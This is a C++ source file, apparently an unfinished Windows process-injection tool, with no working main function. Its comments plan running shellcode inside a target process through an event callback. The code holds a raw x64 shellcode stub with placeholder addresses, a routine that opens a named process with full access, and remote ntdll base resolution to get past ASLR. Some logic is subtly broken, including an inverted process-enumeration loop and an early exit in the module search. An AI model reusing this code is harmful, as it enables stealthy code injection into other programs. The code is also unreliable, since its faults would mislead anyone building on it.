// mechanims flips from one local single step to two-stage corss process setup
// TODO !!
/*
1ST
	event must belong to the target process
	and callback must be executable inside target process as well
	registration needs to happen inside the target process

2ND
	create event + write shellcode to executable memory
	and trigger event

	ASLR - resolve NTDLL for the remote process, not using
	our own function pointer 

3RD
	use one executing primtive to only run the stub
*/

#include <iostream>
#include <Windows.h>
#include <winternl.h>
#include <TlHelp32.h>
#include <Psapi.h>
#include <wchar.h>

unsigned char asm_Stub[] = {
	0x53, 0x41, 0x54, 0x41, 0x55, 0x48, 0x83, 0xEC, 0x50, 0x33, 0xC9, 0x33,
	0xD2, 0x45, 0x33, 0xC0, 0x45, 0x33, 0xC9, 0x48, 0xB8, 0x33, 0x33, 0x33,
	0x33, 0x33, 0x33, 0x33, 0x33, 0xFF, 0xD0, 0x48, 0x8B, 0xD8, 0x48, 0xC7,
	0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8D, 0x4C, 0x24, 0x30,
	0x48, 0x8B, 0xD3, 0x4C, 0x8D, 0x05, 0x00, 0x00, 0x00, 0x00, 0x45, 0x33,
	0xC9, 0x48, 0xC7, 0x44, 0x24, 0x20, 0xFF, 0xFF, 0xFF, 0xFF, 0x48, 0xC7,
	0x44, 0x24, 0x28, 0x08, 0x00, 0x00, 0x00, 0x48, 0xB8, 0x33, 0x33, 0x33,
	0x33, 0x33, 0x33, 0x33, 0x33, 0xFF, 0xD0, 0x4C, 0x8B, 0x64, 0x24, 0x30,
	0x48, 0x8B, 0xCB, 0x48, 0xB8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33,
	0x33, 0xFF, 0xD0, 0x49, 0x8B, 0xCC, 0x48, 0xC7, 0xC2, 0xFF, 0xFF, 0xFF,
	0xFF, 0x48, 0xB8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0xFF,
	0xD0, 0x48, 0x83, 0xC4, 0x50, 0x41, 0x5D, 0x41, 0x5C, 0x5B, 0xC3, 0x53,
	0x48, 0x83, 0xEC, 0x20, 0x48, 0xB8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33,
	0x33, 0x33, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x20, 0x5B, 0xC3
};



BOOL ENumProcess(wchar_t *lpProcessName, _Out_ HANDLE *hProcess) {
	HANDLE hSnapShot = NULL;
	PROCESSENTRY32W ProcEntry = { 0 };
	ProcEntry.dwSize = sizeof(PROCESSENTRY32W);
	hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (hSnapShot == INVALID_HANDLE_VALUE) { printf("[!] CreateToolhelp32Snapshot failed \n"); CloseHandle(hSnapShot); return FALSE; }
	if (!Process32FirstW(hSnapShot, &ProcEntry)) { printf("[!] Process32FirstW failed \n"); CloseHandle(hSnapShot); return FALSE; }
	do {
		if (_wcsicmp(lpProcessName, ProcEntry.szExeFile) == 0) {
			*hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, ProcEntry.th32ProcessID);
			if (*hProcess != NULL) { CloseHandle(hSnapShot); return TRUE; }
			else {
				printf("[!] OpenProcess failed with error %lu \n", GetLastError()); CloseHandle(hSnapShot); return FALSE;
			}
		}
	} while (!Process32NextW(hSnapShot, &ProcEntry));
	printf("[!] Process %ls not found \n", lpProcessName);
	CloseHandle(hSnapShot);
	return FALSE;
}

// helper for offset for 3333333333333333h
int findpattern(const unsigned char* data, size_t DataSize, unsigned char byteval) {
	for (int x = 0; x < DataSize - 8; x++) {
		if (data[x] == byteval) {
			return (int)x;
		}
	}
	return -1;
}

// enumerate the target process module - different baseaddress
uint64_t GetNtdllBase(HANDLE hProc) {
	HMODULE lpModule[1024];
	DWORD cbNeeded;
	uint64_t ntdllBase = 0;
	if (EnumProcessModulesEx(hProc, lpModule, sizeof(lpModule), &cbNeeded, LIST_MODULES_ALL)) {
		// full lpModule / size of the single HMODULE to get the correct size
		for (unsigned int i = 0; i < (cbNeeded / sizeof(HMODULE)); i++) {
			wchar_t TaretModule[MAX_PATH];
			if (GetModuleFileNameExW(hProc, lpModule[i], TaretModule, sizeof(TaretModule) / sizeof(wchar_t))) {
				if (wcsstr(TaretModule, L"ntdll.dll")) { ntdllBase = (uint64_t)lpModule[i]; }
				break;
			}
		}
	}
	else { printf("[!] EnumProcessModulesEx failed. Error: %lu\n", GetLastError()); }
	return ntdllBase;
}

int wmain(int argc, wchar_t *argv[]) {



	return 0;
}